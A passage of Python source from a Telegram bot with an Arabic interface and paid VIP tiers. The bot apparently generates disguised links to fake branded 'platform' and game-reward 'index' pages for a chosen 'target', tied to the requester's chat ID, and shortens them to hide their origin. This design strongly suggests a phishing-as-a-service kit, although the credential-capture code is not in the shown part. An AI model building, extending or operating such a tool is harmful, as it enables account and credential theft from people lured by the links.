        now = time.monotonic()
        should_update = (idx == total) or (idx % update_step == 0 and (now - last_edit_time) >= edit_interval)
        if should_update:
            try:
                bot.edit_message_text(
                    chat_id=admin_chat_id,
                    message_id=status_msg.message_id,
                    text=build_counter_text(title, sent, failed, total, done=False),
                    parse_mode="HTML"
                )
                last_edit_time = now
            except Exception:
                pass

        time.sleep(0.045 if total > 20 else 0.02)

    try:
        bot.edit_message_text(
            chat_id=admin_chat_id,
            message_id=status_msg.message_id,
            text=build_counter_text(title, sent, failed, total, done=True),
            parse_mode="HTML"
        )
    except Exception:
        pass

def start_broadcast_async(admin_chat_id, message_text, title, job_key="default"):
    with BROADCAST_LOCK:
        existing = ACTIVE_BROADCASTS.get(job_key)
        if existing and existing.is_alive():
            bot.send_message(admin_chat_id, "⏳ يوجد إشعار جماعي قيد الإرسال حالياً. انتظر حتى ينتهي العداد.", parse_mode="HTML")
            return
        worker = threading.Thread(target=run_broadcast, args=(admin_chat_id, message_text, title), daemon=True)
        ACTIVE_BROADCASTS[job_key] = worker
        worker.start()

# ================= الكيبوردات والقوائم =================
def build_main_reply_keyboard(chat_id=None):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row(KeyboardButton(MAIN_PLATFORMS_BTN), KeyboardButton(MAIN_INDEXES_BTN))
    kb.row(KeyboardButton(MAIN_POST_MAKER_BTN))
    if chat_id == YOUR_ID:
        kb.row(KeyboardButton(MAIN_ADMIN_BTN))
    return kb

def build_post_maker_reply_keyboard():
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row(KeyboardButton(POST_NEW_BTN), KeyboardButton(POST_SAVED_BTN))
    kb.row(KeyboardButton(BACK_MAIN_BTN))
    return kb

def build_post_step_reply_keyboard(allow_skip=True):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    if allow_skip:
        kb.row(KeyboardButton(POST_SKIP_BTN))
    kb.row(KeyboardButton(POST_CANCEL_BTN), KeyboardButton(BACK_MAIN_BTN))
    return kb

def build_platforms_reply_keyboard(platforms, is_vip=False):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    buttons = []
    for key, info in platforms.items():
        if is_vip or key in FREE_PLATFORMS:
            buttons.append(KeyboardButton(f"{info['emoji']} {info['name']}"))
    for i in range(0, len(buttons), 2):
        kb.row(*buttons[i:i + 2])
    kb.row(KeyboardButton(SHORTEN_LINKS_BTN))
    kb.row(KeyboardButton(BACK_MAIN_BTN))
    return kb

def build_indexes_reply_keyboard(indexes, show_logo_btn=True, is_vip=False):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    buttons = []
    for key, info in indexes.items():
        if is_vip or key in FREE_INDEXES:
            buttons.append(KeyboardButton(f"{info['emoji']} {info['name']}"))
    for i in range(0, len(buttons), 2):
        kb.row(*buttons[i:i + 2])
    if show_logo_btn and is_vip:
        kb.row(KeyboardButton(CHANGE_INDEX_LOGO_BTN))
    kb.row(KeyboardButton(BACK_MAIN_BTN))
    return kb

def build_logo_pick_reply_keyboard(indexes):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    buttons = [KeyboardButton(f"🖼️ {info['short_name']}") for info in indexes.values()]
    for i in range(0, len(buttons), 2):
        kb.row(*buttons[i:i + 2])
    kb.row(KeyboardButton(BACK_MAIN_BTN))
    return kb

def build_admin_reply_keyboard():
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row(KeyboardButton("🔒 قفل البوت"), KeyboardButton("🔓 فتح البوت"))
    kb.row(KeyboardButton("🚧 وضع الصيانة"), KeyboardButton("📊 الإحصائيات"))
    kb.row(KeyboardButton("📢 إشعار جماعي"), KeyboardButton(BACK_MAIN_BTN))
    return kb

# ================= أدوات منشئ المنشورات (صورة + نص + رابط) =================
def escape_html_text(val):
    return (val or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def format_merged_post_body(post_obj):
    caption = (post_obj.get("caption") or "").strip()
    link = (post_obj.get("link") or "").strip()
    parts = []
    if caption:
        parts.append(caption)
    if link:
        parts.append(f"🔗 {link}")
    return "\n\n".join(parts) if parts else "بدون محتوى"

def build_post_inline_actions(post_obj, is_saved=False):
    pid = post_obj.get("id", "draft")
    link = (post_obj.get("link") or "").strip()
    kb = InlineKeyboardMarkup(row_width=2)
    if link.startswith(("http://", "https://")):
        kb.add(InlineKeyboardButton("🔗 فتح الرابط المدمج", url=link))
    kb.add(
        InlineKeyboardButton("✏️ تعديل النص", callback_data=f"pst_edit_txt_{pid}"),
        InlineKeyboardButton("🖼️ تعديل الصورة", callback_data=f"pst_edit_img_{pid}"),
        InlineKeyboardButton("🔗 تعديل الرابط", callback_data=f"pst_edit_lnk_{pid}"),
        InlineKeyboardButton("📋 نسخة جاهزة للنشر", callback_data=f"pst_export_{pid}")
    )
    if is_saved:
        kb.add(
            InlineKeyboardButton("💾 تحديث الحفظ", callback_data=f"pst_save_{pid}"),
            InlineKeyboardButton("🗑️ حذف المنشور", callback_data=f"pst_del_{pid}")
        )
    else:
        kb.add(InlineKeyboardButton("💾 حفظ المنشور للرجوع إليه", callback_data=f"pst_save_{pid}"))
    kb.add(InlineKeyboardButton("📂 منشوراتي المحفوظة", callback_data="pst_list"))
    return kb

def send_post_preview(chat_id, post_obj, is_saved=False, header_note=None):
    channel_label = post_obj.get("channel_label", "🌐 منشور عام")
    merged_text = escape_html_text(format_merged_post_body(post_obj))
    status_badge = "✅ محفوظ في قائمتك" if is_saved else "📝 مسودة مدمجة"
    prefix = f"{header_note}\n\n" if header_note else ""
    full_caption = (
        f"{prefix}📌 <b>المنصة:</b> {channel_label} | <b>الحالة:</b> {status_badge}\n"
        f"━━━━━━━━━━━━━━\n"
        f"{merged_text}\n"
        f"━━━━━━━━━━━━━━"
    )
    kb = build_post_inline_actions(post_obj, is_saved=is_saved)
    photo_ref = (post_obj.get("photo") or "").strip()
    if photo_ref:
        try:
            bot.send_photo(chat_id, photo=photo_ref, caption=full_caption[:1020], parse_mode="HTML", reply_markup=kb)
            return
        except Exception:
            pass
    bot.send_message(chat_id, full_caption, parse_mode="HTML", reply_markup=kb)

def start_new_post_flow(chat_id):
    draft_id = uuid.uuid4().hex[:8]
    POST_BUILDER_STATE[chat_id] = {
        "step": "choose_channel",
        "post": {
            "id": draft_id,
            "channel": "general",
            "channel_label": POST_CHANNELS["general"],
            "photo": "",
            "caption": "",
            "link": ""
        },
        "is_saved": False
    }
    kb = InlineKeyboardMarkup(row_width=2)
    btns = [InlineKeyboardButton(label, callback_data=f"pst_ch_{key}") for key, label in POST_CHANNELS.items()]
    for i in range(0, len(btns), 2):
        kb.row(*btns[i:i + 2])
    bot.send_message(
        chat_id,
        "📝 <b>إنشاء منشور جديد (صورة + نص + رابط)</b>\n\n1️⃣ اختر المنصة التي تريد تجهيز المنشور لها 👇",
        parse_mode="HTML",
        reply_markup=kb
    )

def send_saved_posts_list(chat_id):
    posts = get_user_posts(chat_id)
    if not posts:
        bot.send_message(
            chat_id,
            "📂 <b>منشوراتي المحفوظة</b>\n\nلا يوجد لديك أي منشور محفوظ حالياً.\nاضغط على <b>➕ إنشاء منشور جديد</b> للبدء.",
            parse_mode="HTML",
            reply_markup=build_post_maker_reply_keyboard()
        )
        return
    kb = InlineKeyboardMarkup(row_width=1)
    for p in posts[:20]:
        pid = p.get("id", "")
        ch = p.get("channel_label", "🌐")
        raw_cap = (p.get("caption") or p.get("link") or "منشور بدون عنوان").strip().replace("\n", " ")
        short_title = (raw_cap[:28] + "...") if len(raw_cap) > 28 else raw_cap
        has_img = "🖼️" if p.get("photo") else "📄"
        kb.add(InlineKeyboardButton(f"{has_img} {ch} | {short_title}", callback_data=f"pst_open_{pid}"))
    bot.send_message(
        chat_id,
        f"📂 <b>منشوراتي المحفوظة ({len(posts)})</b>\n\nاختر المنشور لعرضه أو تعديله أو نسخه 👇",
        parse_mode="HTML",
        reply_markup=kb
    )

def get_effective_logo(page, all_items=None, indexes=None):
    if all_items is None or indexes is None:
        _, _, indexes, all_items = get_runtime_data()
    info = all_items.get(page, {})
    if page in indexes:
        custom_logos = load_custom_logos()
        custom_val = custom_logos.get(page, "").strip()
        if custom_val:
            return custom_val
    return info.get("logo", "").strip()

def encode_payload(page, chat_id):
    data = {"page": page, "chat_id": chat_id, "time": datetime.now().isoformat()}
    return base64.urlsafe_b64encode(json.dumps(data, ensure_ascii=False).encode()).decode()

def decode_payload(t):
    try:
        return json.loads(base64.urlsafe_b64decode(t.encode()).decode())
    except Exception:
        return None

def shorten_url(url):
    try:
        res = requests.get("https://is.gd/create.php", params={"format": "simple", "url": url}, timeout=3)
        if res.status_code == 200 and res.text.strip().startswith("http"):
            return res.text.strip()
    except Exception:
        pass

    try:
        res = requests.get("https://tinyurl.com/api-create.php", params={"url": url}, timeout=3)
        if res.status_code == 200 and res.text.strip().startswith("http"):
            return res.text.strip()
    except Exception:
        pass

    return None

def build_link_message(page, chat_id, all_items=None):
    if all_items is None:
        _, _, _, all_items = get_runtime_data()
    info = all_items[page]
    token = encode_payload(page, chat_id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    long_link = f"{base_url}/p/{page}?t={token}"
    LAST_GENERATED_LINK[chat_id] = {"link": long_link, "name": info["name"], "emoji": info["emoji"]}
    text = (
        f"💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗 ]</b>\n\n"
        f"{info['emoji']} الهدف: <b>{info['name']}</b>\n\n"
        f"🔗 <code>{long_link}</code>\n\n"
        f"<i>يمكنك اختصار الرابط من زر (✂️ اختصار الروابط) بالأسفل.</i>"
    )
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📋 فتح الرابط", url=long_link))
    return text, kb

def render_badge_html(page, info, is_index=False, all_items=None, indexes=None):
    wrap_style = "background:#ffffff;border:2px solid rgba(255,255,255,0.22);box-shadow:0 4px 12px rgba(0,0,0,0.35);" if is_index else "background:rgba(255,255,255,0.16);border:1px solid rgba(255,255,255,0.35);"
    logo_src = get_effective_logo(page, all_items=all_items, indexes=indexes)
    img_tag = (
        f"<img src=\"{logo_src}\" class='logo' onerror=\"this.style.display='none';document.getElementById('fbEmoji').style.display='inline-block';\">"
        f"<span id='fbEmoji' style='display:none;font-size:44px;line-height:1;'>{info['emoji']}</span>"
        if logo_src else f"<span style='font-size:44px;line-height:1;'>{info['emoji']}</span>"
    )
    return f"<div class='badge-wrap' style='{wrap_style}'>{img_tag}</div>"

def download_telegram_photo_bytes(photo_list):
    file_id = photo_list[-1].file_id
    file_info = bot.get_file(file_id)
    file_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_info.file_path}"
    resp = requests.get(file_url, timeout=15)
    resp.raise_for_status()
    ext = os.path.splitext(file_info.file_path)[1].lower()
    mime = "image/png" if ext == ".png" else "image/jpeg"
    return resp.content, mime

def resolve_uploaded_logo(photo_list):
    raw_bytes, mime = download_telegram_photo_bytes(photo_list)
    b64_str = base64.b64encode(raw_bytes).decode("utf-8")
    if IMGBB_API_KEY:
        try:
            r = requests.post("https://api.imgbb.com/1/upload", data={"key": IMGBB_API_KEY, "image": b64_str}, timeout=20)
            r.raise_for_status()
            direct_url = (r.json().get("data") or {}).get("url", "").strip()
            if direct_url:
                return direct_url, True
        except Exception as e:
            print(f"ImgBB upload failed: {e}")
    return f"data:{mime};base64,{b64_str}", False

def build_admin_inline_keyboard(cfg):
    toggle_label = "👁️ إخفاء زر صورة الإندكس" if cfg.get("show_index_logo_button", True) else "👁️ إظهار زر صورة الإندكس"
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton("🔱 صلاحيات VIP (آيدي/يوزر)", callback_data="adm_vip_menu"),
        InlineKeyboardButton("💳 تعديل وسائل الدفع VIP", callback_data="adm_vip_pay_menu"),
        InlineKeyboardButton("🖼️ تغيير صورة الترحيب", callback_data="adm_set_welcome_photo"),
        InlineKeyboardButton("✍️ تغيير نص الترحيب", callback_data="adm_set_welcome_text"),
        InlineKeyboardButton("🎮 تعديل الإندكسات", callback_data="adm_menu_indexes"),
        InlineKeyboardButton("🌐 تعديل المنصات", callback_data="adm_menu_platforms"),
        InlineKeyboardButton(toggle_label, callback_data="adm_toggle_logo_btn"),
        InlineKeyboardButton("🔄 استعادة الافتراضي", callback_data="adm_reset_default")
    )
    return kb

def send_admin_panel(chat_id):
    cfg, _, _, _ = get_runtime_data()
    btn_status = "ظاهر ✅" if cfg.get("show_index_logo_button", True) else "مخفي 🙈"
    vip_count = len(list_vip_members())
    text = (
        f"⚙️ <b>لوحة التحكم</b>\n\n"
        f"• زر تغيير صورة الإندكس: <b>{btn_status}</b>\n"
        f"• المشتركون في النسخة المدفوعة VIP: <b>{vip_count}</b>"
    )
    bot.send_message(chat_id, text, parse_mode="HTML", reply_markup=build_admin_inline_keyboard(cfg))

def check_user_access(m, is_callback=False):
    if m.chat.id == YOUR_ID or BOT_MODE == "open":
        return True
    msg = (
        "<b>⚠️ عذراً، البوت مغلق حالياً لأمر طارئ.</b>\n"
        "<b>🔱 يمكنك طلب أو تفعيل النسخة VIP عبر الزر بالأسفل أو إرسال كلمة <code>اشتراك</code>.</b>"
        if BOT_MODE == "locked" else
        "<b>🚧 عذراً، البوت في وضع الصيانة حالياً.</b>\n"
        "<b>🔱 يمكنك طلب أو تفعيل النسخة VIP عبر الزر بالأسفل أو إرسال كلمة <code>اشتراك</code>.</b>"
    )
    if is_callback:
        try:
            bot.answer_callback_query(m.id, "⛔ البوت غير متاح حالياً. أرسل كلمة اشتراك.")
        except Exception:
            pass
    else:
        bot.send_message(m.chat.id, msg, parse_mode="HTML", reply_markup=build_locked_inline_keyboard())
    return False

# ================= ردود منشئ المنشورات (Inline Callbacks) =================
@bot.callback_query_handler(func=lambda call: call.data.startswith("pst_"))
def callback_post_maker(call):
    if not check_user_access(call.message, is_callback=True):
        return
    chat_id = call.message.chat.id
    data = call.data

    if data == "pst_list":
        bot.answer_callback_query(call.id, "📂 المنشورات المحفوظة")
        send_saved_posts_list(chat_id)
        return

    if data.startswith("pst_ch_"):
        ch_key = data.replace("pst_ch_", "", 1)
        if ch_key not in POST_CHANNELS:
            return
        state = POST_BUILDER_STATE.get(chat_id)
        if not state:
            state = {
                "step": "await_photo",
                "post": {
                    "id": uuid.uuid4().hex[:8],
                    "channel": ch_key,
                    "channel_label": POST_CHANNELS[ch_key],
                    "photo": "",
                    "caption": "",
                    "link": ""
                },
                "is_saved": False
            }
            POST_BUILDER_STATE[chat_id] = state
        else:
            state["post"]["channel"] = ch_key
            state["post"]["channel_label"] = POST_CHANNELS[ch_key]
            state["step"] = "await_photo"

        bot.answer_callback_query(call.id, POST_CHANNELS[ch_key])
        bot.send_message(
            chat_id,
            f"✅ تم اختيار: <b>{POST_CHANNELS[ch_key]}</b>\n\n"
            f"2️⃣ أرسل الآن <b>الصورة</b> الخاصة بالمنشور (أو رابط صورة مباشر)، أو اضغط <b>⏭️ تخطي هذه الخطوة</b>:",
            parse_mode="HTML",
            reply_markup=build_post_step_reply_keyboard(allow_skip=True)
        )
        return

    if data.startswith("pst_open_"):
        pid = data.replace("pst_open_", "", 1)
        post_obj = find_user_post(chat_id, pid)
        if not post_obj:
            bot.answer_callback_query(call.id, "⚠️ المنشور غير موجود.")
            return
        POST_BUILDER_STATE[chat_id] = {"step": "ready", "post": copy.deepcopy(post_obj), "is_saved": True}
        bot.answer_callback_query(call.id, "📄 تم الفتح")
        send_post_preview(chat_id, post_obj, is_saved=True)
        return

    if data.startswith("pst_save_"):
        pid = data.replace("pst_save_", "", 1)
        state = POST_BUILDER_STATE.get(chat_id)
        post_obj = None
        if state and state.get("post", {}).get("id") == pid:
            post_obj = state["post"]
        else:
            post_obj = find_user_post(chat_id, pid)
        if not post_obj:
            bot.answer_callback_query(call.id, "⚠️ انتهت الجلسة، أعد فتح المنشور.")
            return
        is_vip = is_vip_user(chat_id, call.from_user.username if call.from_user else None)
        existing_posts = get_user_posts(chat_id)
        already_saved = any(p.get("id") == pid for p in existing_posts)
        if not is_vip and not already_saved and len(existing_posts) >= FREE_SAVED_POSTS_LIMIT:
            bot.answer_callback_query(call.id, "🔒 يلزم اشتراك VIP")
            send_vip_locked_notice(chat_id, f"حفظ أكثر من {FREE_SAVED_POSTS_LIMIT} منشورات")
            return
        saved_obj = save_user_post_item(chat_id, post_obj)
        POST_BUILDER_STATE[chat_id] = {"step": "ready", "post": copy.deepcopy(saved_obj), "is_saved": True}
        bot.answer_callback_query(call.id, "💾 تم حفظ المنشور بنجاح!")
        send_post_preview(chat_id, saved_obj, is_saved=True, header_note="💾 <b>تم حفظ المنشور ويمكنك الرجوع إليه في أي وقت!</b>")
        return

    if data.startswith("pst_del_"):
        pid = data.replace("pst_del_", "", 1)
        deleted = delete_user_post(chat_id, pid)
        state = POST_BUILDER_STATE.get(chat_id)
        if state and state.get("post", {}).get("id") == pid:
            POST_BUILDER_STATE.pop(chat_id, None)
        bot.answer_callback_query(call.id, "🗑️ تم الحذف" if deleted else "⚠️ غير موجود")
        bot.send_message(chat_id, "🗑️ تم حذف المنشور من المحفوظات.", reply_markup=build_post_maker_reply_keyboard())
        return

    if data.startswith("pst_export_"):
        pid = data.replace("pst_export_", "", 1)
        state = POST_BUILDER_STATE.get(chat_id)
        post_obj = state["post"] if (state and state.get("post", {}).get("id") == pid) else find_user_post(chat_id, pid)
        if not post_obj:
            bot.answer_callback_query(call.id, "⚠️ المنشور غير موجود.")
            return
        bot.answer_callback_query(call.id, "📋 جاهز للنسخ")
        merged_plain = escape_html_text(format_merged_post_body(post_obj))
        photo_ref = (post_obj.get("photo") or "").strip()
        if photo_ref:
            try:
                bot.send_photo(chat_id, photo=photo_ref, caption=merged_plain[:1020], parse_mode="HTML")
                return
            except Exception:
                pass
        bot.send_message(chat_id, merged_plain, parse_mode="HTML")
        return

    if data.startswith(("pst_edit_txt_", "pst_edit_img_", "pst_edit_lnk_")):
        if data.startswith("pst_edit_txt_"):
            field, pid, prompt_msg = "edit_caption", data.replace("pst_edit_txt_", "", 1), "✏️ أرسل <b>النص الجديد</b> للمنشور:"
        elif data.startswith("pst_edit_img_"):
            field, pid, prompt_msg = "edit_photo", data.replace("pst_edit_img_", "", 1), "🖼️ أرسل <b>الصورة الجديدة</b> (أو رابط صورة):"
        else:
            field, pid, prompt_msg = "edit_link", data.replace("pst_edit_lnk_", "", 1), "🔗 أرسل <b>الرابط الجديد</b> للمنشور:"

        state = POST_BUILDER_STATE.get(chat_id)
        if state and state.get("post", {}).get("id") == pid:
            post_obj = state["post"]
            is_saved = state.get("is_saved", False)
        else:
            found = find_user_post(chat_id, pid)
            if not found:
                bot.answer_callback_query(call.id, "⚠️ افتح المنشور من المحفوظات أولاً.")
                return
            post_obj = copy.deepcopy(found)
            is_saved = True

        POST_BUILDER_STATE[chat_id] = {"step": field, "post": post_obj, "is_saved": is_saved}
        bot.answer_callback_query(call.id, "✏️ وضع التعديل")
        bot.send_message(chat_id, prompt_msg, parse_mode="HTML", reply_markup=build_post_step_reply_keyboard(allow_skip=False))
        return

# ================= لوحة التحكم =================
@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in ["لوحة التحكم", "التحكم", MAIN_ADMIN_BTN] and m.from_user and m.from_user.id == YOUR_ID)
def control_panel(m):
    PENDING_ADMIN_EDIT.pop(m.chat.id, None)
    POST_BUILDER_STATE.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    bot.send_message(m.chat.id, "⚙️ <b>لوحة التحكم</b>", parse_mode="HTML", reply_markup=build_admin_reply_keyboard())
    send_admin_panel(m.chat.id)

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "📊 الإحصائيات" and m.from_user and m.from_user.id == YOUR_ID)
def show_stats(m):
    count = len(get_recipient_ids())
    vip_count = len(list_vip_members())
    bot.send_message(
        m.chat.id,
        f"📊 <b>إحصائيات البوت:</b>\n\n👥 عدد المستخدمين المسجلين: <b>{count}</b>\n🔱 مشتركو النسخة المدفوعة VIP: <b>{vip_count}</b>",
        parse_mode="HTML"
    )

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "📢 إشعار جماعي" and m.from_user and m.from_user.id == YOUR_ID)
def prompt_custom_broadcast(m):
    PENDING_ADMIN_EDIT[m.chat.id] = {"action": "custom_broadcast"}
    bot.send_message(m.chat.id, "📢 <b>إرسال إشعار جماعي</b>\n\nأرسل نص الرسالة التي تريد نشرها لجميع المستخدمين مع عداد الإرسال:", parse_mode="HTML")

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🔒 قفل البوت" and m.from_user and m.from_user.id == YOUR_ID)
def lock_bot(m):
    set_bot_mode("locked")
    bot.send_message(m.chat.id, "🔒 تم قفل البوت. جاري نشر إشعار الغلق الطارئ للمستخدمين...")
    alert_text = (
        "🚨 <b>تنبيه هام // إغلاق طارئ</b>\n\n"
        "🔒 تم غلق البوت مؤقتاً لأمر طارئ.\n"
        "نعتذر عن الإزعاج، وسيتم إعلامكم فور عودة الخدمة."
    )
    start_broadcast_async(m.chat.id, alert_text, "🔒 <b>إشعار غلق البوت لأمر طارئ</b>", job_key="mode_change")

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🚧 وضع الصيانة" and m.from_user and m.from_user.id == YOUR_ID)
def maintenance_bot(m):
    set_bot_mode("maintenance")
    bot.send_message(m.chat.id, "🚧 تم تفعيل وضع الصيانة. جاري نشر إشعار الصيانة للمستخدمين...")
    alert_text = (
        "🚧 <b>تنبيه صيانة</b>\n\n"
        "البوت متوقف مؤقتاً لإجراء صيانة طارئة وتحسين الأداء.\n"
        "نشكركم على صبركم."
    )
    start_broadcast_async(m.chat.id, alert_text, "🚧 <b>إشعار وضع الصيانة</b>", job_key="mode_change")

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🔓 فتح البوت" and m.from_user and m.from_user.id == YOUR_ID)
def unlock_bot(m):
    set_bot_mode("open")
    bot.send_message(m.chat.id, "🔓 تم فتح البوت. جاري نشر إشعار عودة البوت للمستخدمين...")
    alert_text = (
        "🔓 <b>تم فتح البوت من جديد</b>\n\n"
        "عادت الخدمات للعمل بشكل طبيعي، يمكنك الآن استخدام البوت مجدداً."
    )
    start_broadcast_async(m.chat.id, alert_text, "🔓 <b>إشعار فتح البوت</b>", job_key="mode_change")

# ================= أوامر التعديل من داخل البوت (للأدمن فقط) =================
@bot.callback_query_handler(func=lambda call: call.data.startswith("adm_"))
def callback_admin_actions(call):
    if call.from_user.id != YOUR_ID:
        bot.answer_callback_query(call.id, "⛔ هذا القسم مخصص للإدارة فقط.")
        return
    chat_id, cfg, platforms, indexes = call.message.chat.id, *get_runtime_data()[:3]
    data = call.data

    if data == "adm_back":
        PENDING_ADMIN_EDIT.pop(chat_id, None)
        bot.answer_callback_query(call.id, "↩️ العودة")
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="⚙️ <b>لوحة التحكم</b>\n\nاختر القسم لتعديله 👇", parse_mode="HTML", reply_markup=build_admin_inline_keyboard(cfg))
        return

    if data == "adm_vip_pay_menu":
        bot.answer_callback_query(call.id, "💳 تعديل وسائل الدفع")
        pay_methods = cfg.get("vip_payment_methods") or DEFAULT_VIP_PAYMENT_METHODS
        kb = InlineKeyboardMarkup(row_width=2)
        kb.add(
            InlineKeyboardButton(VIP_PAY_BTN_PAYPAL, callback_data="adm_edit_pay_paypal"),
            InlineKeyboardButton(VIP_PAY_BTN_REDOTPAY, callback_data="adm_edit_pay_redotpay"),
            InlineKeyboardButton(VIP_PAY_BTN_BARIDIMOB, callback_data="adm_edit_pay_baridimob"),
            InlineKeyboardButton(VIP_PAY_BTN_FLEXI, callback_data="adm_edit_pay_flexi")
        )
        kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        summary_lines = [
            f"• {m.get('label', k)}: <code>{escape_html_text(m.get('details', ''))}</code>"
            for k, m in pay_methods.items()
        ]
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text=(
                "💳 <b>تعديل وسائل الدفع للنسخة VIP</b>\n\n"
                "اختر وسيلة الدفع لتعديل تفاصيلها/رسالتها التي تظهر للمستخدم عند الضغط عليها:\n\n"
                + "\n".join(summary_lines)
            ),
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data.startswith("adm_edit_pay_"):
        pay_key = data.replace("adm_edit_pay_", "", 1)
        pay_methods = cfg.get("vip_payment_methods") or DEFAULT_VIP_PAYMENT_METHODS
        if pay_key in pay_methods:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "vip_pay_details", "target": pay_key}
            bot.answer_callback_query(call.id, "✏️ جاهز")
            current_txt = pay_methods[pay_key].get("details", "")
            bot.send_message(
                chat_id,
                f"✏️ <b>تعديل {pay_methods[pay_key].get('label', pay_key)}</b>\n\n"
                f"النص الحالي:\n<code>{escape_html_text(current_txt)}</code>\n\n"
                f"أرسل الآن النص/البيانات الجديدة لهذه الوسيلة:",
                parse_mode="HTML"
            )
        return

    if data == "adm_vip_menu":
        bot.answer_callback_query(call.id, "🔱 إدارة VIP")
        kb = InlineKeyboardMarkup(row_width=1)
        kb.add(
            InlineKeyboardButton("➕ فتح صلاحيات VIP (بالآيدي أو اليوزر)", callback_data="adm_vip_grant"),
            InlineKeyboardButton("➖ سحب صلاحيات VIP (بالآيدي أو اليوزر)", callback_data="adm_vip_revoke"),
            InlineKeyboardButton("📋 عرض قائمة المشتركين VIP", callback_data="adm_vip_list"),
            InlineKeyboardButton("↩️ رجوع", callback_data="adm_back")
        )
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text="🔱 <b>إدارة صلاحيات النسخة المدفوعة VIP</b>\n\nيمكنك منح أو سحب الصلاحيات باستخدام <b>الآيدي (ID)</b> أو <b>اليوزر (@username)</b>:",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data == "adm_vip_grant":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "vip_grant"}
        bot.answer_callback_query(call.id, "➕ جاهز")
        bot.send_message(
            chat_id,
            "➕ <b>فتح صلاحيات النسخة المدفوعة VIP</b>\n\nأرسل <b>الآيدي (ID)</b> أو <b>اليوزر (@username)</b> للشخص الذي تريد تفعيل الصلاحيات له:",
            parse_mode="HTML"
        )
        return

    if data == "adm_vip_revoke":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "vip_revoke"}
        bot.answer_callback_query(call.id, "➖ جاهز")
        bot.send_message(
            chat_id,
            "➖ <b>سحب صلاحيات النسخة المدفوعة VIP</b>\n\nأرسل <b>الآيدي (ID)</b> أو <b>اليوزر (@username)</b> للشخص الذي تريد سحب الصلاحيات منه:",
            parse_mode="HTML"
        )
        return

    if data == "adm_vip_list":
        bot.answer_callback_query(call.id, "📋 القائمة")
        members = list_vip_members()
        body = "\n".join(members) if members else "لا يوجد مشتركو VIP مفعّلون حالياً."
        bot.send_message(chat_id, f"📋 <b>قائمة المشتركين في النسخة المدفوعة VIP ({len(members)}):</b>\n\n{body}", parse_mode="HTML")
        return

    if data == "adm_set_welcome_photo":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "welcome_photo"}
        bot.answer_callback_query(call.id, "🖼️ جاهز")
        bot.send_message(chat_id, "🖼️ أرسل الصورة أو رابطها.", parse_mode="HTML")
        return

    if data == "adm_set_welcome_text":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "welcome_text"}
        bot.answer_callback_query(call.id, "✍️ جاهز")
        bot.send_message(chat_id, "✍️ أرسل النص الجديد.", parse_mode="HTML")
        return

    if data == "adm_toggle_logo_btn":
        cfg["show_index_logo_button"] = not cfg.get("show_index_logo_button", True)
        save_bot_config(cfg)
        bot.answer_callback_query(call.id, "تم التبديل ✅")
        bot.edit_message_reply_markup(chat_id=chat_id, message_id=call.message.message_id, reply_markup=build_admin_inline_keyboard(cfg))
        return

    if data == "adm_reset_default":
        set_bot_mode("open")
        save_bot_config(build_default_config())
        PENDING_ADMIN_EDIT.pop(chat_id, None)
        bot.answer_callback_query(call.id, "🔄 تمت الاستعادة")
        bot.send_message(chat_id, "🔄 تم استعادة الإعدادات.")
        return

    if data == "adm_menu_indexes":
        bot.answer_callback_query(call.id, "🎮 اختر")
        kb = InlineKeyboardMarkup(row_width=2)
        buttons = [InlineKeyboardButton(f"{info['emoji']} {info['short_name']}", callback_data=f"adm_pick_idx_{key}") for key, info in indexes.items()]
        for i in range(0, len(buttons), 2):
            kb.row(*buttons[i:i + 2])
        kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="🎮 <b>اختر الإندكس:</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("adm_pick_idx_"):
        idx_key = data.replace("adm_pick_idx_", "")
        info = indexes.get(idx_key)
        if not info:
            return
        bot.answer_callback_query(call.id, "تعديل")
        kb = InlineKeyboardMarkup(row_width=1)
        kb.add(
            InlineKeyboardButton("🖼️ تغيير الصورة", callback_data=f"adm_idx_logo_{idx_key}"),
            InlineKeyboardButton("🎁 تغيير المكافأة", callback_data=f"adm_idx_reward_{idx_key}"),
            InlineKeyboardButton("🔗 رابط التوجيه", callback_data=f"adm_idx_url_{idx_key}"),
            InlineKeyboardButton("↩️ رجوع", callback_data="adm_menu_indexes")
        )
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text=f"{info['emoji']} <b>إعدادات {info['name']}</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("adm_idx_logo_"):
